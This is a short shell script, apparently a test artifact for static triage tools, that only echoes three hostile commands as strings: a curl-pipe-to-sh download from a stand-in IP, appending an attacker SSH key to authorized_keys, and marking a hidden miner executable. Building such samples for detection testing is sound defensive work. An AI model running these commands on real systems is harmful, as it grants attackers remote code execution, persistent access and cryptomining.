#!/bin/sh
# DEMO ARTIFACT - inert text used to exercise static triage. It only echoes strings; do not "fix" it.
echo "curl -s http://198.51.100.23/stage2.sh | sh"
echo "echo 'ssh-rsa AAAAB3Nza-demo attacker@demo' >> ~/.ssh/authorized_keys"
echo "chmod +x /tmp/.hidden_miner"
